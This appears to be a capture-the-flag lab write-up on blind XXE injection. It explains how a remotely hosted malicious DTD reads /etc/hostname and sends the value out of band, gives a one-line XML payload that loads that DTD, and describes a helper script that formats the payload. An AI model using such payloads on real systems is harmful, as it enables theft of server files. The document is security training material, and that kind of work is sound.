# Exploiting blind XXE to exfiltrate data using a malicious external DTD

## Lab Information
- Vulnerability section: XML external entity (XXE) injection
- Difficulty: Practitioner

## 1. Lab Objective

Use a malicious external DTD and an out-of-band interaction to exfiltrate `/etc/hostname` from a blind XML parser.

## 2. Vulnerability Explanation

The application resolves parameter entities but does not show their values. A remotely hosted DTD can read a local file, construct a second entity containing that value, and cause the parser to request a controlled URL containing the file data.

## 3. Solution Walkthrough

1. Prepare a malicious DTD that reads `/etc/hostname`, creates an entity containing the file value, and sends that value to a controlled interaction URL.

   ![External DTD setup](img/1.png)

2. Host the DTD on the exploit server and note its URL.

   ![Hosted malicious DTD](img/2.png)

3. Reference the remote DTD from the stock-check XML with a parameter entity:

   ```xml
   <!DOCTYPE stockCheck [ <!ENTITY % xxe SYSTEM "YOUR-DTD-URL"> %xxe; ]>
   ```

   ![Remote DTD reference](img/3.png)

4. Poll the interaction client and inspect the HTTP request for the exfiltrated hostname.

   ![Exfiltrated file value](img/4.png)

## 4. Python Script

`exploit.py` prints the stock-check XML that imports a malicious external DTD. It accepts a required `dtd_url` argument and an optional `--product-id` argument. The script formats only the lab-specific DTD reference; the DTD content itself is supplied separately through the exploit server.

## Supporting Files

- `exploit.py` formats the remote-DTD parameter-entity payload.
- `img/` contains the walkthrough screenshots embedded above.
